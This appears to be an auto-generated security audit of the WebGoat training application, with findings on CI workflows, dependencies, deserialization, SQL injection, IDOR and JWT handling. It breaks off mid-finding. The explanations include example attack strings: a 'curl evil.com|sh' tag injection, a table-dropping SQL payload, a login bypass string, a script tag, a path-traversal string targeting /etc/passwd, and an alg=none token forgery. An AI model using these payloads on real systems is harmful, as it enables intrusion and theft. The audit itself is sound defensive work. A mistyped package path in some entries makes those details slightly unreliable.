
## .github/workflows/build.yml

### [MEDIUM] Unpinned third-party GitHub Actions (supply-chain / CI/CD weakness)
- **File**: `.github/workflows/build.yml:19,21,29,31,41`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Component) / CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
  19                  uses: actions/checkout@v7
  21                  uses: actions/setup-python@v7
  29                  uses: pre-commit/action@v3.0.1
  31                  uses: pre-commit-ci/lite-action@v1.2.0
  41              -   uses: actions/checkout@v7
```
- **Explanation**: The workflow references third-party actions by mutable major-version tags (e.g., `@v7`, `@v3.0.1`). These tags can be force-updated by the action maintainers or, if the repository is compromised, by an attacker. Since the workflow runs on `pull_request` events (including from forks) and on `push` to `main`, a malicious update to any of these actions could execute arbitrary code in the CI environment with access to repository secrets (e.g., Maven credentials, GitHub tokens). This is a supply-chain attack vector. The `pre-commit-ci/lite-action` is particularly risky as it is a third-party action that may process untrusted pull-request content. The fix is to pin actions to a full commit SHA (e.g., `actions/checkout@<full-sha>`) and verify the source.

## .github/workflows/release.yml

### [HIGH] Command Injection via GitHub Tag Name in Maven and Shell Commands
- **File**: `.github/workflows/release.yml:23-31`
- **CWE**: CWE-78
- **Evidence**:
```yaml
- name: "Set labels for ${{ github.ref }}"
  run: |
    echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
    WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
    echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
- name: Build with Maven
  run: |
    mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
    mvn --no-transfer-progress install -DskipTests
```
- **Explanation**: The workflow is triggered by a tag push (`on: push: tags: v*`). The tag name (`github.ref_name`) is directly interpolated into shell commands and Maven arguments without sanitization. An attacker who can create a tag (e.g., a contributor with push access, or via a malicious PR that gets merged and tagged) can inject arbitrary shell commands. For example, a tag named `v1; curl evil.com|sh;` would execute arbitrary code in the CI runner with the permissions of the `GITHUB_TOKEN` (which has `contents: write`). This could lead to exfiltration of secrets (e.g., `DOCKERHUB_TOKEN`), modification of the repository, or supply-chain attacks by pushing malicious artifacts. The `if: github.repository == 'WebGoat/WebGoat'` check does not prevent this because the tag can be pushed to the main repository by anyone with write access, and the injection occurs before any repository ownership validation.

### [MEDIUM] Insecure Handling of GitHub Token in Third-Party Actions
- **File**: `.github/workflows/release.yml:113-124`
- **CWE**: CWE-522
- **Evidence**:
```yaml
- name: Push the changes to new branch
  uses: devops-infra/action-commit-push@v1.5.0
  with:
      github_token: "${{ secrets.GITHUB_TOKEN }}"
      add_timestamp: true
      commit_message: "chore: back to snapshot after ${{ github.ref_name }}"
      force: false

- name: Create PR
  uses: devops-infra/action-pull-request@v1.4.0
  with:
      github_token: "${{ secrets.GITHUB_TOKEN }}"
      title: "chore: back to snapshot after ${{ github.ref_name }}"
      target_branch: main
```
- **Explanation**: The workflow uses third-party actions (`devops-infra/action-commit-push` and `devops-infra/action-pull-request`) pinned to mutable tags (e.g., `v1.5.0`, `v1.4.0`). These actions receive the `GITHUB_TOKEN` with `contents: write` and `pull-requests: write` permissions. If these actions are compromised (e.g., via a malicious update to the tag, or a supply-chain attack on the action repository), the token could be exfiltrated or misused. Additionally, the tag name `${{ github.ref_name }}` is interpolated into the commit message and PR title, which could be used for injection into the action's internal logic if not properly escaped. While this is a supply-chain risk, it is a real security concern for CI/CD pipelines. The use of mutable tags for third-party actions is a known insecure practice.

### [LOW] Potential Secret Exposure via Build Arguments
- **File**: `.github/workflows/release.yml:70-71, 83-84`
- **CWE**: CWE-200
- **Evidence**:
```yaml
build-args: |
  webgoat_version=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The `webgoat_version` build argument is passed to Docker builds. While this value is derived from the tag name and is not a secret itself, if the tag name contains special characters (e.g., `$`, backticks, or newlines), it could be interpreted by the Docker build process in unexpected ways, potentially leading to injection into the Dockerfile or build context. However, since the tag name is already used in shell commands (see the HIGH finding), this is a lower-severity consequence of the same root cause. The impact is limited because the build argument is not a secret, but it could still cause unexpected behavior in the Docker build.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Use of outdated and vulnerable dependencies (XStream, commons-collections, jjwt)
- **File**: `pom.xml:71,112,146-149,161-164`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```xml
<commons-collections.version>3.2.1</commons-collections.version>
...
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
  <version>${jjwt.version}</version>
</dependency>
```
- **Explanation**: The project pins several libraries with known critical vulnerabilities:
  - **XStream 1.4.5** (CVE-2017-7957, CVE-2016-3674, etc.) is vulnerable to multiple deserialization attacks (RCE) via crafted XML payloads. XStream 1.4.5 is from 2016 and has numerous known CVEs.
  - **commons-collections 3.2.1** (CVE-2015-7501) is vulnerable to deserialization RCE via `InvokerTransformer` gadget chains.
  - **jjwt 0.9.1** (CVE-2018-1000533) is vulnerable to a JWT signature bypass (algorithm confusion) allowing attackers to forge tokens.
  These are explicitly pinned in the dependency management and used in the application. An attacker can exploit these to achieve remote code execution or authentication bypass. The comment "do not update necessary for lesson" indicates these are intentionally kept vulnerable, but this is still a real security risk in a deployed application.

### [MEDIUM] Insecure default configuration (SSL disabled)
- **File**: `pom.xml:105`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```xml
<webgoat.sslenabled>false</webgoat.sslenabled>
```
- **Explanation**: The application is configured to run with SSL disabled by default. This means all traffic, including authentication credentials and session cookies, is transmitted in cleartext over the network. An attacker on the network can intercept credentials, session tokens, and other sensitive data. This is a default configuration that would be used in production unless explicitly overridden.

### [MEDIUM] Hardcoded credentials/configuration in build profile
- **File**: `pom.xml:783-789`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```xml
<environment>
  <WEBGOAT_SSLENABLED>${webgoat.sslenabled}</WEBGOAT_SSLENABLED>
  <WEBGOAT_HOST>127.0.0.1</WEBGOAT_HOST>
  <WEBGOAT_PORT>${webgoat.port}</WEBGOAT_PORT>
  <WEBGOAT_CONTEXT>${webgoat.context}</WEBGOAT_CONTEXT>
  <WEBWOLF_HOST>127.0.0.1</WEBWOLF_HOST>
  <WEBWOLF_PORT>${webwolf.port}</WEBWOLF_PORT>
  <WEBWOLF_CONTEXT>${webwolf.context}</WEBWOLF_CONTEXT>
</environment>
```
- **Explanation**: The build profile hardcodes the host as `127.0.0.1` and disables SSL. While this is for local testing, if this profile is accidentally used in a production deployment, the application would bind to localhost only (potentially causing availability issues) and run without encryption. More critically, the `WEBGOAT_SSLENABLED=false` default means the application runs insecurely by default. This is a configuration weakness that could lead to exposure of sensitive data if deployed without proper overrides.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-77`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        ...
      } catch (IOException e) {
        log.error("IO Exception", e);
      }
    }
}
```
- **Explanation**: The `readObject` method is overridden to execute arbitrary OS commands based on the `taskAction` field deserialized from the stream. An attacker who can control the serialized data (e.g., by sending a crafted payload to an endpoint that deserializes user input) can set `taskAction` to a command like `ping -c 1 attacker.com` or `sleep 5` (within the 22-character limit) to execute arbitrary system commands on the server. The `Runtime.getRuntime().exec()` call directly executes the attacker-controlled string without any sanitization or validation beyond a weak prefix check and length limit. This allows full remote code execution with the privileges of the application process, leading to complete compromise of the server, data exfiltration, or lateral movement. The time validation check (`requestedExecutionTime`) can be bypassed by setting the field to a valid current timestamp in the serialized payload.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [HIGH] Path Traversal via Thymeleaf Template Resolution
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:78-92`
- **CWE**: CWE-22
- **Evidence**:
```java
protected ITemplateResource computeTemplateResource(
    IEngineConfiguration configuration,
    String ownerTemplate,
    String template,
    String resourceName,
    String characterEncoding,
    Map<String, Object> templateResolutionAttributes) {
  try (var is =
      resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
    return new StringTemplateResource(
        new String(is.readAllBytes(), StandardCharsets.UTF_8));
  } catch (IOException e) {
    return null;
  }
}
```
- **Explanation**: The `lessonThymeleafTemplateResolver` directly concatenates the `resourceName` (which is derived from user-controlled template names in lesson content) with the `classpath:` prefix and loads it without any path validation or sanitization. An attacker who can control the template name (e.g., via a lesson parameter that gets passed to Thymeleaf's `th:include` or `th:replace`) can use path traversal sequences like `../../../../etc/passwd` to read arbitrary files from the classpath or filesystem. Since the resolver reads the file content and returns it as a template, this can lead to arbitrary file disclosure, including sensitive configuration files, credentials, or source code. The `FileTemplateResolver` is configured with `setOrder(1)` and is used for lesson templates, making it reachable through user-controlled template paths.

### [MEDIUM] Insecure Default Configuration - SpringEL Compiler Enabled
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:141`
- **CWE**: CWE-917
- **Evidence**:
```java
engine.setEnableSpringELCompiler(true);
```
- **Explanation**: Enabling the SpringEL compiler in Thymeleaf can increase the risk of expression language injection if user input is ever reflected in template expressions. While the compiler itself is not inherently vulnerable, it can make certain expression-based attacks more reliable and can bypass some sandboxing protections. If any lesson template uses user-controlled data in Thymeleaf expressions (e.g., `th:text="${param}"`), an attacker could potentially achieve remote code execution through SpringEL injection. This is a security-relevant configuration choice that should be disabled unless absolutely necessary, especially in a security training application where lessons may intentionally introduce vulnerabilities.

### [LOW] Potential Information Disclosure via Resource Handler Configuration
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:165-184`
- **CWE**: CWE-200
- **Evidence**:
```java
registry
    .addResourceHandler("/lesson_templates/**")
    .addResourceLocations(
        lessonScanner.applyPattern("classpath:/lessons/%s/templates/").toArray(String[]::new));
```
- **Explanation**: The resource handlers expose lesson template files directly via HTTP endpoints (e.g., `/lesson_templates/**`). While this is intended for serving static lesson content, it also exposes the raw template source files, which may contain sensitive information such as internal logic, comments, or embedded credentials. An attacker could access these files to gain insight into the application's internal structure, potentially aiding in further attacks. The exposure of template source code is a minor information disclosure risk, especially in a security training context where lessons may contain intentionally vulnerable code patterns.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled globally for the entire application. This allows an attacker to craft malicious web pages that, when visited by an authenticated user, can trigger state-changing requests (e.g., POST to `/mail`, user profile updates, or any other authenticated endpoint) without the user's consent. Since the application relies on session cookies (JSESSIONID) for authentication, a victim's browser will automatically include the session cookie with cross-origin requests, enabling CSRF attacks. The impact is that an attacker can perform actions on behalf of the victim, such as sending emails, modifying account settings, or accessing/modifying data.

### [HIGH] Insecure password storage with NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 (Weak Cryptography for Passwords)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, which performs no password encoding/hashing at all. Passwords are stored and compared in plaintext. If the user database is compromised, all credentials are immediately exposed. Additionally, this violates OWASP security best practices and makes the application vulnerable to credential theft and offline password cracking. An attacker who gains access to the database or logs can directly read all user passwords.

### [MEDIUM] Security headers disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: All security headers (e.g., `X-Content-Type-Options`, `X-Frame-Options`, `Content-Security-Policy`, `Strict-Transport-Security`) are disabled. This leaves the application vulnerable to clickjacking (UI redressing), MIME sniffing attacks, and reduces protection against XSS and other browser-based attacks. An attacker can embed the application in an iframe to trick users into performing unintended actions, or exploit missing CSP to inject malicious content.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on mailbox endpoints allows cross-user data access and deletion
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}

@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The `POST /mail` and `DELETE /mail` endpoints do not verify that the authenticated user owns the email being created or deleted. An attacker can:
  1. **POST /mail**: Craft an `Email` JSON payload with `recipient` set to any username (e.g., another user's account) and arbitrary `sender`/`contents`. This allows an attacker to inject fake emails into any user's mailbox, potentially enabling phishing or social engineering attacks within the application.
  2. **DELETE /mail**: Delete **all** emails in the entire mailbox repository, not just the authenticated user's emails. This is a destructive action affecting all users, causing data loss and denial of service.

  The `GET /mail` and `GET /mail/count` endpoints correctly filter by the authenticated username, but the write/delete endpoints lack any ownership checks. An authenticated attacker can exploit this to manipulate or destroy other users' data.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via schema name in JdbcTemplate
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The `username` is directly concatenated into a SQL `CREATE SCHEMA` statement without any sanitization or parameterization. An attacker who can control the username (e.g., during registration) can inject arbitrary SQL by including a double quote (`"`) followed by SQL statements. For example, a username like `x"; DROP TABLE users; --` would execute `CREATE SCHEMA "x"; DROP TABLE users; --" authorization dba`, potentially dropping tables or performing other destructive operations. Since this runs with database privileges (likely DBA), the impact is critical data loss or full database compromise.

### [MEDIUM] Stored XSS via username in welcome email
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:65-66`
- **CWE**: CWE-79
- **Evidence**:
```java
.contents(
    "Hi "
        + username
        + ",\n\n"
```
- **Explanation**: The `username` is embedded directly into the email content without HTML encoding. If the email is rendered as HTML in the mailbox interface, an attacker who registers with a username containing HTML/JavaScript (e.g., `<script>alert(1)</script>`) will have that script executed when the email is viewed by the user. This can lead to session hijacking, phishing, or other client-side attacks against the user viewing the email.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication Bypass via Missing User-Specific Verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
}
```
- **Explanation**: The `verifyAccount` method accepts a `userId` parameter but completely ignores it. It always validates the submitted security questions against the hardcoded `verifyUserId` (1223445) and its associated answers. An attacker can pass any `userId` (including their own or a victim's) and, if they know the static security answers ("Dr. Watson" and "Baker Street" – which are hardcoded and publicly visible in the source), they can bypass authentication for any account. Even without knowing the answers, the method returns `true` if the submitted map contains both keys with any values that match the hardcoded ones, but since the answers are static and exposed in the code, this is trivially exploitable. The impact is full authentication bypass for any user account in the application.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: The `password_login` parameter is concatenated directly into the SQL query string despite using a `PreparedStatement`. An attacker can bypass the password check by injecting SQL into the `password_login` parameter. For example, sending `password_login = ' OR '1'='1` will make the query return a row, causing the application to return the flag. Additionally, the `username_login` parameter is also injectable, though it is first checked to equal "Larry". The impact is full authentication bypass and exposure of the challenge flag, and potentially arbitrary SQL execution against the database.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Use of non-standard RSA public exponent
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The code randomly selects a public exponent from a list of Fermat primes (3, 5, 17, 257, 65537). While 65537 is the standard secure choice, using smaller exponents like 3, 5, or 17 can lead to cryptographic weaknesses. Small public exponents can make RSA vulnerable to attacks such as the Coppersmith attack or low-exponent attacks when the same message is encrypted to multiple recipients. This is a deliberate insecure configuration in the WebGoat training application, but it represents a real cryptographic weakness that could be exploited in a production context.

### [LOW] Potential information disclosure through exception logging
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:75-77, 104-106`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
    log.error("Signature signing failed", e);
}
```
- **Explanation**: The exception stack traces are logged at ERROR level. If the application is configured with verbose logging in production, these stack traces could reveal internal implementation details, file paths, or other sensitive information that could aid an attacker in further exploitation. While this is a training application, the pattern of logging full stack traces for cryptographic operations is a security anti-pattern that should be avoided in production systems.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of weak cryptographic hash (MD5) for password hashing
- **File**: `src/main/java/org/owebgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The code uses MD5, a cryptographically broken hash algorithm, to hash secrets. MD5 is vulnerable to collision attacks and is considered insecure for password storage. An attacker can easily brute-force or use rainbow tables to recover the plaintext secret from the MD5 hash. While this is a deliberately vulnerable lesson in WebGoat, the use of MD5 for any real-world password hashing would be a security weakness. The impact is that the secret can be trivially recovered, compromising the authentication mechanism.

### [LOW] Insecure random number generator for secret selection
- **File**: `src/main/java/org/owebgoat/lessons/cryptography/HashingAssignment.java:37,55`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: The code uses `java.util.Random`, which is not cryptographically secure. An attacker who can predict the seed or observe the output sequence could predict which secret was selected. However, since the secrets are from a small hardcoded list of 5 common passwords, the practical impact is minimal—an attacker can simply try all 5 possibilities. This is a minor weakness in the context of this lesson, but using `SecureRandom` would be more appropriate for any security-sensitive selection.

### [LOW] Hardcoded secrets in source code
- **File**: `src/main/java/org/owebgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets are hardcoded in the source code. While this is intentional for the WebGoat lesson, in a real application, hardcoded secrets would be a vulnerability. An attacker with access to the source code (or decompiled bytecode) could trivially recover the secrets. The impact is that the authentication can be bypassed by anyone who knows these values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Signature verification uses untrusted modulus parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:70`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
if (CryptoUtil.verifyMessage(modulus, signature, keyPair.getPublic())) {
```
- **Explanation**: The `verifyMessage` method is called with the raw `modulus` parameter supplied by the attacker, not the validated `tempModulus` that was checked against the actual public key modulus. The code first validates `tempModulus` (which may be padded with "00") against the public key modulus, but then passes the original, unvalidated `modulus` string to the signature verification. An attacker can supply a different modulus value that passes the length check but does not match the actual public key, potentially causing the signature verification to operate on attacker-controlled data. This could allow bypassing the signature check if `verifyMessage` uses the modulus to reconstruct or validate the public key, or if the verification logic has weaknesses when given an inconsistent modulus. The impact is that an attacker may be able to forge a valid response without possessing the private key, compromising the integrity of the signing verification process.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Deserialization of Attacker-Controlled Data (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and directly passed to `ObjectInputStream.readObject()` without any filtering or allow-listing of classes. An attacker can craft a malicious serialized Java object (e.g., using gadgets like `VulnerableTaskHolder` or other classes on the classpath) that executes arbitrary code during deserialization. The check `if (!(o instanceof VulnerableTaskHolder))` occurs *after* `readObject()` has already deserialized the object, so any malicious `readObject`/`readResolve`/gadget chain is triggered before the type check. This leads to remote code execution (RCE) on the server. The `VulnerableTaskHolder` class itself is designed to execute commands (e.g., via `Runtime.exec`) when deserialized, making this trivially exploitable. The delay check (3000–7000 ms) is not a security control and can be bypassed by the attacker.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifier generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session ID is generated by incrementing a predictable counter (`++id`) and concatenating it with the current epoch milliseconds. The initial value is derived from `java.util.Random`, which is not cryptographically secure and can be predicted if an attacker can observe a few generated IDs. Since the counter increments sequentially, an attacker who observes one valid session ID can trivially predict all future session IDs (e.g., `id+1`, `id+2`, etc.) and the timestamp component is also predictable. This allows an attacker to forge valid session IDs and hijack active sessions, bypassing authentication. The vulnerability is amplified by the fact that `authorizedUserAutoLogin()` automatically creates authenticated sessions with a 75% probability, making session hijacking straightforward.

### [MEDIUM] Session fixation via predictable auto-login
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: The `authorizedUserAutoLogin()` method automatically creates and stores an authenticated session ID with a 75% probability on every authentication attempt. Because the session ID generation is predictable (as described above), an attacker can pre-compute the next session ID that will be generated and wait for the system to auto-authenticate it. The attacker can then use that session ID to impersonate an authenticated user without any credentials. This effectively provides a backdoor authentication mechanism that can be exploited by predicting the session ID sequence.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) – Unauthorized Profile Modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The endpoint accepts a `userId` path parameter and directly uses it to create and modify a `UserProfile` object without verifying that the authenticated user (`authUserId`) has permission to edit that profile. The only check performed is whether the submitted profile's `userId` differs from the authenticated user's ID, but this check is inverted – it explicitly allows modification when the IDs differ. An attacker can change the `userId` path parameter to any arbitrary user ID (e.g., another user's ID) and submit a crafted JSON body with a different `userId` field to modify another user's profile (color and role). This is a classic IDOR vulnerability that allows unauthorized modification of other users' data. The impact is privilege escalation (by setting role to 0 or 1) and data tampering of other users' profiles.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) - Missing Horizontal Access Control
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint `/IDOR/profile/{userId}` accepts a user-controlled `userId` path parameter and directly uses it to construct a `UserProfile` object without any authorization check to verify the authenticated user (`tom`) is authorized to access the requested profile. The only check is that the requested `userId` differs from the authenticated user's ID, but this does not prevent accessing other users' profiles. An attacker authenticated as `tom` can enumerate arbitrary user IDs (e.g., `2342388`) and retrieve their profile data, including potentially sensitive personal information. The code comment even acknowledges the missing horizontal access control check. This is a classic IDOR vulnerability that allows unauthorized access to other users' data.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] JWT Algorithm Confusion (alg=none) Allows Authentication Bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
  }
  return ok(success(this).build());
}
```
- **Explanation**: The `checkout` endpoint parses the JWT with `Jwts.parser().setSigningKey(JWT_PASSWORD)` but does not enforce a specific algorithm. The jjwt library (version used here) will accept tokens signed with the `none` algorithm if the header `alg` is set to `none`. An attacker can craft a JWT with header `{"alg":"none","typ":"JWT"}` and payload `{"user":"Tom","admin":"false"}`, sign it with an empty signature, and send it to `/JWT/refresh/checkout`. The parser will accept it without verifying any signature, and the code explicitly treats `alg=none` as a successful condition (line 95-96). This allows an unauthenticated attacker to impersonate user "Tom" and pass the lesson check. The same weakness exists in the `newToken` endpoint (line 121), where an attacker can forge a token with `alg=none` to obtain new valid tokens for any user.

### [MEDIUM] Hardcoded JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT signing key is hardcoded in the source code. Any attacker who obtains the source code (which is public for WebGoat) can forge valid JWTs for any user, including "Tom", and bypass authentication entirely. This is a critical weakness in a real-world application, though in this training context it is intentional. The hardcoded secret allows trivial token forgery and impersonation of any user.

### [MEDIUM] Insecure JWT IssuedAt Timestamp (Future Date)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
